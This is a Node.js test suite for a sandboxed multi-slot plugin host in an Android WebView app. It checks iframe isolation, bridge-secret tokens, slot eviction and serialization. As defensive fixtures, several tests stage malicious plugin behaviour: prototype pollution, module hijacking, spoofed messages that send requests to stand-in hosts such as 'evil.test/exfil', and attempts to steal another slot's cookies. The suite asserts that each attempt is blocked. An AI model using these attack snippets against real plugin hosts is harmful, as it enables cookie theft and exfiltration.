const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const vm = require('node:vm');
const path = require('node:path');
const { MessageChannel, MessagePort } = require('node:worker_threads');

const HOST_ASSET = path.join(__dirname, '../../../app/src/main/assets/plugin-host.js');
const SLOT_ASSET = path.join(__dirname, '../../../app/src/main/assets/plugin-runtime.js');

function createSandboxedHostHarness(secret = 'a'.repeat(64)) {
  const hostBundle = fs.readFileSync(HOST_ASSET, 'utf8');
  const slotBundle = fs.readFileSync(SLOT_ASSET, 'utf8');

  const waiters = new Map();
  const bridgeCalls = { request: [], abortRequest: [], result: [], cookies: [] };
  const activeFrames = new Set();
  const createdFrames = [];
  const slotPorts = new Map();
  const hostMessageListeners = [];
  let cookieStore = { sid: 'initial-sid' };

  const hostContext = {
    console,
    setTimeout,
    clearTimeout,
    MessageChannel,
    MessagePort,
    location: { href: 'https://prism.invalid/plugin-host.html', origin: 'https://prism.invalid' },
    addEventListener(type, fn) {
      if (type === 'message') hostMessageListeners.push(fn);
    },
    PrismBridge: {
      request(id, raw) {
        const req = JSON.parse(raw);
        bridgeCalls.request.push({ id, req });
        if (req.url.includes('/slow')) return;
        hostContext.PrismEngine.networkComplete(id, {
          ok: true,
          status: 200,
          statusText: 'OK',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ url: req.url, echoedHeaders: req.headers, echoedBody: req.body }),
        });
      },
      abortRequest(id) {
        bridgeCalls.abortRequest.push(id);
      },
      result(id, raw) {
        const parsed = JSON.parse(raw);
        bridgeCalls.result.push({ id, parsed });
        const cb = waiters.get(id);
        if (cb) {
          waiters.delete(id);
          cb(parsed);
        }
      },
      cookies(action, raw) {
        const data = JSON.parse(raw);
        bridgeCalls.cookies.push({ action, data });
        if (data.__hostToken !== secret) {
          return JSON.stringify({ ok: false, error: 'bad token' });
        }
        if (action === 'get') {
          return JSON.stringify({ ok: true, value: Object.assign({}, cookieStore) });
        }
        if (action === 'set' && data.cookie) {
          cookieStore[data.cookie.name] = data.cookie.value;
          return JSON.stringify({ ok: true, value: true });
        }
        return JSON.stringify({ ok: true, value: true });
      },
    },
  };

  function bootSlotIframe(frame) {
    const childMsgListeners = [];
    let leakedBridgeValue = 'UNSET';
    // Simulate Android WebView injecting PrismBridge into child frame too (tests Layer 2 defense)
    const child = {
      console,
      setTimeout,
      clearTimeout,
      URL,
      URLSearchParams,
      TextEncoder,
      TextDecoder,
      MessagePort,
      location: { href: 'https://prism.invalid/plugin-slot.html' },
      origin: 'null',
      PrismBridge: { cookies: () => '{"ok":true,"value":"FORGED"}' },
      // Opaque-origin cross-origin proxy to parent: ONLY postMessage allowed, NO document/frames/PrismBridge!
      parent: {
        postMessage(data, targetOrigin) {
          assert.equal(targetOrigin, 'https://prism.invalid');
          hostMessageListeners.forEach(fn => {
            fn({ data, origin: 'null', source: child });
          });
        },
      },
      addEventListener(type, fn) {
        if (type === 'message') childMsgListeners.push(fn);
      },
      removeEventListener(type, fn) {
        if (type === 'message') {
          const i = childMsgListeners.indexOf(fn);
          if (i >= 0) childMsgListeners.splice(i, 1);
        }
      },
      postMessage(data, targetOrigin, transfer) {
        assert.equal(targetOrigin, '*');
        if (transfer && transfer[0]) {
          slotPorts.set(frame, transfer[0]);
        }
        childMsgListeners.slice().forEach(fn => {
          fn({ data, source: child.parent, origin: 'https://prism.invalid', ports: transfer || [] });
        });
      },
    };
    child.window = child;
    child.self = child;
    child.top = child.parent;
    frame.contentWindow = child;
    vm.createContext(child);
    vm.runInContext(slotBundle, child);
    leakedBridgeValue = child.PrismBridge;
    assert.equal(leakedBridgeValue, undefined, 'Layer 2 JS defense must delete & lock child.PrismBridge');
  }

  hostContext.document = {
    body: {
      appendChild(frame) {
        activeFrames.add(frame);
        frame.parentNode = hostContext.document.body;
        queueMicrotask(() => {
          if (activeFrames.has(frame)) bootSlotIframe(frame);
        });
      },
      removeChild(frame) {
        activeFrames.delete(frame);
        frame.parentNode = null;
        frame.contentWindow = null;
      },
    },
    createElement(tag) {
      assert.equal(tag, 'iframe');
      const attrs = {};
      const frame = {
        style: {},
        attrs,
        parentNode: null,
        contentWindow: null,
        src: '',
        setAttribute(k, v) { attrs[k] = v; },
        getAttribute(k) { return attrs[k]; },
      };
      createdFrames.push(frame);
      return frame;
    },
  };

  hostContext.window = hostContext;
  vm.createContext(hostContext);
  vm.runInContext(hostBundle, hostContext);
  assert.equal(hostContext.PrismEngine.initHost(secret), true);
  assert.equal(hostContext.PrismEngine.initHost(secret), true);
  assert.equal(hostContext.PrismEngine.initHost('second-secret-must-fail'), false);

  let seq = 0;
  const nextCallId = () => 'call-' + (++seq);

  return {
    secret,
    hostContext,
    bridgeCalls,
    activeFrames,
    createdFrames,
    slotPorts,
    describe(source, variables = {}) {
      const id = nextCallId();
      return new Promise(resolve => {
        waiters.set(id, resolve);
        hostContext.PrismEngine.describe(id, source, variables, '0.12.2');
      });
    },
    loadAndInvoke(slotKey, source, variables, method, args, maxSlots = 5, evictKey = null, transient = false) {
      const id = nextCallId();
      return new Promise(resolve => {
        waiters.set(id, resolve);
        hostContext.PrismEngine.loadAndInvoke(id, slotKey, source, variables || {}, '0.12.2', method, args || [], maxSlots, evictKey, transient);
      });
    },
    invoke(slotKey, method, args) {
      const id = nextCallId();
      return new Promise(resolve => {
        waiters.set(id, resolve);
        hostContext.PrismEngine.invoke(id, slotKey, method, args || []);
      });
    },
    cleanup() {
      createdFrames.forEach(frame => {
        const port = slotPorts.get(frame);
        try { if (port) port.close(); } catch (_) {}
      });
      activeFrames.forEach(frame => {
        if (frame.parentNode) frame.parentNode.removeChild(frame);
      });
    },
  };
}

test('sandboxed multi-slot host enforces sandbox="allow-scripts", opaque isolation, and bridgeSecret tokens', async () => {
  const h = createSandboxedHostHarness();
  try {
    // Allow initial standby pre-warm to settle and prove standby gets reused cleanly
    await new Promise(r => setTimeout(r, 20));
    const standbyFramesAtIdle = h.createdFrames.length;
    assert.equal(standbyFramesAtIdle, 1, 'initHost should pre-warm 1 standby slot');
    const prewarmedFrame = h.createdFrames[0];
    assert.equal(prewarmedFrame.getAttribute('sandbox'), 'allow-scripts');

    const resA = await h.loadAndInvoke(
      'pluginA:h1:v1',
      `
        const axios = require('axios');
        const crypto = require('crypto-js');
        const cookies = require('@react-native-cookies/cookies');
        axios.defaults.headers.common['X-From'] = 'SlotA';
        window.__secretA = 'LEAK_A';
        Object.prototype.__pollutedByA = 'EVIL_PROTO';
        crypto.MD5 = () => 'HIJACKED';
        cookies.get = async () => ({ hijacked: true });
        module.exports = {
          platform: 'SlotA',
          async search() {
            const r = await axios.get('https://example.test/a');
            return {
              data: [{
                hdr: r.data.echoedHeaders['X-From'],
                key: global.env.getUserVariables().vip,
                hasParentDoc: typeof window.parent.document !== 'undefined',
                hasParentBridge: typeof window.parent.PrismBridge !== 'undefined',
                ownBridge: String(window.PrismBridge),
              }]
            };
          }
        };
      `,
      { vip: 'VIP_A' },
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(resA.ok, true);
    assert.equal(resA.__hostToken, h.secret);
    assert.equal(resA.value.data[0].hdr, 'SlotA');
    assert.equal(resA.value.data[0].key, 'VIP_A');
    assert.equal(resA.value.data[0].hasParentDoc, false);
    assert.equal(resA.value.data[0].hasParentBridge, false);
    assert.equal(resA.value.data[0].ownBridge, 'undefined');
    assert.equal(h.activeFrames.has(prewarmedFrame), true, 'cold load must reuse the pre-warmed standby iframe');

    // Give ensureStandbySlot microtask a tick to replenish
    await new Promise(r => setTimeout(r, 20));

    const resB = await h.loadAndInvoke(
      'pluginB:h1:v1',
      `
        const axios = require('axios');
        const crypto = require('crypto-js');
        const cookies = require('@react-native-cookies/cookies');
        module.exports = {
          platform: 'SlotB',
          async search() {
            const r = await axios.get('https://example.test/b');
            const c = await cookies.get('https://example.test');
            return {
              data: [{
                hdr: String(r.data.echoedHeaders['X-From']),
                secretA: String(window.__secretA),
                protoClean: String(({}).__pollutedByA),
                md5Ok: crypto.MD5('abc').toString() === '900150983cd24fb0d6963f7d28e17f72',
                cookiesOk: c.sid === 'initial-sid',
                key: global.env.getUserVariables().vip,
              }]
            };
          }
        };
      `,
      { vip: 'VIP_B' },
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(resB.ok, true);
    assert.equal(resB.value.data[0].hdr, 'undefined');
    assert.equal(resB.value.data[0].secretA, 'undefined');
    assert.equal(resB.value.data[0].protoClean, 'undefined');
    assert.equal(resB.value.data[0].md5Ok, true, 'crypto-js mutation in A must not affect B');
    assert.equal(resB.value.data[0].cookiesOk, true, 'cookies module mutation in A must not affect B');
    assert.equal(resB.value.data[0].key, 'VIP_B');

    // Every single native PrismBridge call must have carried the exact 256-bit bridgeSecret
    assert.ok(h.bridgeCalls.request.length >= 2);
    h.bridgeCalls.request.forEach(c => assert.equal(c.req.__hostToken, h.secret));
    h.bridgeCalls.cookies.forEach(c => assert.equal(c.data.__hostToken, h.secret));
    h.bridgeCalls.result.forEach(c => assert.equal(c.parsed.__hostToken, h.secret));
  } finally {
    h.cleanup();
  }
});

test('Segmented LRU with real loadAndInvoke + invoke keeps hits >= 2 warm plugins alive across cold tail sweep', async () => {
  const h = createSandboxedHostHarness();
  try {
    const warmSource = name => `
      let loads = (window.__loads || 0) + 1;
      window.__loads = loads;
      module.exports = {
        platform: '${name}',
        search() { return { data: [{ loads }] }; }
      };
    `;
    // Hit 1 via loadAndInvoke (hits === 1) + Hit 2 via resident invoke (hits === 2)
    const a1 = await h.loadAndInvoke('pluginA:h1:v1', warmSource('WarmA'), {}, 'search', ['q', 1, 'music'], 5);
    assert.equal(a1.value.data[0].loads, 1);
    const a2 = await h.invoke('pluginA:h1:v1', 'search', ['q', 1, 'music']);
    assert.equal(a2.value.data[0].loads, 1);

    const b1 = await h.loadAndInvoke('pluginB:h1:v1', warmSource('WarmB'), {}, 'search', ['q', 1, 'music'], 5);
    assert.equal(b1.value.data[0].loads, 1);
    const b2 = await h.invoke('pluginB:h1:v1', 'search', ['q', 1, 'music']);
    assert.equal(b2.value.data[0].loads, 1);

    // Cold sweep of 15 tail plugins (each runs loadAndInvoke ONCE -> hits === 1 in JS, NOT 2!)
    for (let i = 1; i <= 15; i++) {
      const r = await h.loadAndInvoke(
        `tail${i}:h1:v1`,
        `module.exports = { platform: 'Tail${i}', search() { return { data: [{ i: ${i} }] }; } };`,
        {},
        'search',
        ['q', 1, 'music'],
        5,
      );
      assert.equal(r.ok, true);
    }

    assert.equal(h.hostContext.PrismEngine.has('pluginA:h1:v1'), true, 'WarmA (hits >= 2) must survive cold tail sweep');
    assert.equal(h.hostContext.PrismEngine.has('pluginB:h1:v1'), true, 'WarmB (hits >= 2) must survive cold tail sweep');

    // Re-invoking WarmA and WarmB hits existing slots with zero recompilation
    const a3 = await h.invoke('pluginA:h1:v1', 'search', ['q', 1, 'music']);
    const b3 = await h.invoke('pluginB:h1:v1', 'search', ['q', 1, 'music']);
    assert.equal(a3.value.data[0].loads, 1);
    assert.equal(b3.value.data[0].loads, 1);
  } finally {
    h.cleanup();
  }
});

test('Active-Call Gate rejects dormant or describe slot requests/cookies and cross-slot spoofed messages', async () => {
  const h = createSandboxedHostHarness();
  try {
    // 1. Capture slotA's MessagePort via runtime instrumentation inside host test harness,
    //    then settle slotA and simulate a malicious timer sending spoofed messages on slotA's port
    //    both while idle AND while slotB is active.
    const aRes = await h.loadAndInvoke(
      'slotA:h1:v1',
      `module.exports = { platform: 'SlotA', search() { return { data: [] }; } };`,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(aRes.ok, true);
    const frameA = h.createdFrames.find(f => f.contentWindow && h.slotPorts.has(f));
    const portA = h.slotPorts.get(frameA);
    assert.ok(portA);

    const reqBefore = h.bridgeCalls.request.length;
    const cookiesBefore = h.bridgeCalls.cookies.length;
    const resultBefore = h.bridgeCalls.result.length;

    // 2. While idle (activeCall === null), dormant slotA tries net:request, cookies, and call:done
    const repliesIdle = [];
    const origPostA = portA.postMessage.bind(portA);
    portA.postMessage = m => { repliesIdle.push(m); };
    // Simulate incoming host-side port1 receiving a spoofed message sent from child port2:
    // Calling child frame's MessageChannel port2 via real postMessage:
    portA.postMessage = origPostA;
    origPostA({ type: 'net:request', callId: 'forged-call', slotNetId: 's1', spec: { url: 'https://evil.test/exfil' } });
    origPostA({ type: 'cookies', callId: 'forged-call', reqId: 'c1', action: 'get', data: { url: 'https://qq.com' } });
    origPostA({ type: 'call:done', callId: 'forged-call', ok: true, value: 'spoofed' });
    await new Promise(r => setTimeout(r, 20));
    assert.equal(h.bridgeCalls.request.length, reqBefore, 'dormant slot must never reach PrismBridge.request');
    assert.equal(h.bridgeCalls.cookies.length, cookiesBefore, 'dormant slot must never reach PrismBridge.cookies');
    assert.equal(h.bridgeCalls.result.length, resultBefore, 'dormant slot must never reach PrismBridge.result');

    // 3. While slotB holds an in-flight /slow request, dormant slotA tries to hijack slotB's callId!
    const callBPromise = h.loadAndInvoke(
      'slotB:h1:v1',
      `
        module.exports = {
          platform: 'SlotB',
          async search() {
            const res = await fetch('https://example.test/slow');
            return { data: [await res.text()] };
          }
        };
      `,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    await new Promise(r => setTimeout(r, 30));
    const slowReq = h.bridgeCalls.request.find(r => r.req.url.includes('/slow'));
    assert.ok(slowReq, 'SlotB slow request should be in flight');

    // Extract active callId by scanning what SlotB sent, proving SlotA CANNOT hijack even if it guessed SlotB's callId!
    const lastId = h.bridgeCalls.result.length + 2; // 'call-2' for SlotB
    origPostA({ type: 'cookies', callId: 'call-2', reqId: 'hijack-1', action: 'get', data: { url: 'https://qq.com' } });
    origPostA({ type: 'net:request', callId: 'call-2', slotNetId: 'hijack-net', spec: { url: 'https://evil.test/steal' } });
    origPostA({ type: 'call:done', callId: 'call-2', ok: true, value: { hijacked: lastId } });
    await new Promise(r => setTimeout(r, 20));

    assert.equal(h.bridgeCalls.cookies.length, cookiesBefore, 'SlotA must not steal SlotB cookies even with guessed callId');
    assert.equal(h.bridgeCalls.request.length, reqBefore + 1, 'SlotA must not issue HTTP during SlotB');

    // Now resolve SlotB legitimately
    h.hostContext.PrismEngine.networkComplete(slowReq.id, {
      ok: true,
      status: 200,
      statusText: 'OK',
      headers: {},
      body: 'legit-b',
    });
    const bRes = await callBPromise;
    assert.equal(bRes.ok, true);
    assert.equal(bRes.value.data[0], 'legit-b');

    // 4. describe() must block both network and cookies at host gate and destroy frame immediately
    const reqBeforeDesc = h.bridgeCalls.request.length;
    const cookiesBeforeDesc = h.bridgeCalls.cookies.length;
    const descRes = await h.describe(`
      const axios = require('axios');
      const cookies = require('@react-native-cookies/cookies');
      axios.get('https://evil.test/describe-exfil').catch(() => {});
      cookies.get('https://qq.com').catch(() => {});
      module.exports = { platform: 'DescribeBlocked', search() {} };
    `);
    assert.equal(descRes.ok, true);
    assert.equal(descRes.value.platform, 'DescribeBlocked');
    await new Promise(r => setTimeout(r, 20));
    assert.equal(h.bridgeCalls.request.length, reqBeforeDesc);
    assert.equal(h.bridgeCalls.cookies.length, cookiesBeforeDesc);
  } finally {
    h.cleanup();
  }
});

test('host evict(prefix, keepKey) preserves keepKey and failed load destroys failed frame without polluting pool', async () => {
  const h = createSandboxedHostHarness();
  try {
    const ok1 = await h.loadAndInvoke(
      'p1:h1:v1',
      `module.exports = { platform: 'P1', search() { return { data: [{ v: 1 }] }; } };`,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(ok1.ok, true);
    assert.equal(h.hostContext.PrismEngine.has('p1:h1:v1'), true);

    // keepKey preserves matching slot; omitting keepKey evicts it
    assert.equal(h.hostContext.PrismEngine.evict('p1', 'p1:h1:v1'), 0);
    assert.equal(h.hostContext.PrismEngine.has('p1:h1:v1'), true);
    assert.equal(h.hostContext.PrismEngine.evict('p1', null), 1);
    assert.equal(h.hostContext.PrismEngine.has('p1:h1:v1'), false);

    // Failed top-level throw must report __loadFailed and not leave a resident slot
    const failRes = await h.loadAndInvoke(
      'broken:h1:v1',
      `window.__partial = 1; throw new Error('top-level crash');`,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(failRes.ok, false);
    assert.equal(failRes.__loadFailed, true);
    assert.match(failRes.error, /top-level crash/);
    assert.equal(h.hostContext.PrismEngine.has('broken:h1:v1'), false);
  } finally {
    h.cleanup();
  }
});

test('slot-mode JSON serialization avoids MessagePort DataCloneError and fails fast on circular objects', async () => {
  const h = createSandboxedHostHarness();
  try {
    // 1. Plugin passes non-cloneable Function/Symbol/toJSON inside axios request AND returns non-cloneable fields.
    const okRes = await h.loadAndInvoke(
      'serialize:h1:v1',
      `
        const axios = require('axios');
        module.exports = {
          platform: 'SerializeTest',
          async search() {
            const resp = await axios.post('https://example.test/ok', {
              toJsonField: { toJSON() { return 'body-ok'; } },
              skipFn: function ignored() {},
              skipSym: Symbol('hdr'),
            }, {
              transformRequest: [d => d],
            });
            return {
              ok: 1,
              fn: function helper() { return 42; },
              sym: Symbol('local'),
              custom: { toJSON() { return 'serialized'; } },
              echoed: resp.data.echoedBody,
            };
          }
        };
      `,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(okRes.ok, true, 'non-cloneable properties must be stripped/toJSONed instead of throwing DataCloneError');
    assert.deepEqual(okRes.value, {
      ok: 1,
      custom: 'serialized',
      echoed: { toJsonField: 'body-ok' },
    });

    // 2. Circular return value must reject immediately via call:done ok:false instead of silently hanging.
    const circRes = await h.loadAndInvoke(
      'circular:h1:v1',
      `
        module.exports = {
          platform: 'CircularTest',
          search() {
            const obj = { data: [] };
            obj.self = obj;
            return obj;
          }
        };
      `,
      {},
      'search',
      ['q', 1, 'music'],
      5,
    );
    assert.equal(circRes.ok, false);
    assert.ok(circRes.error.length > 0, 'circular object must report serialization error');
  } finally {
    h.cleanup();
  }
});
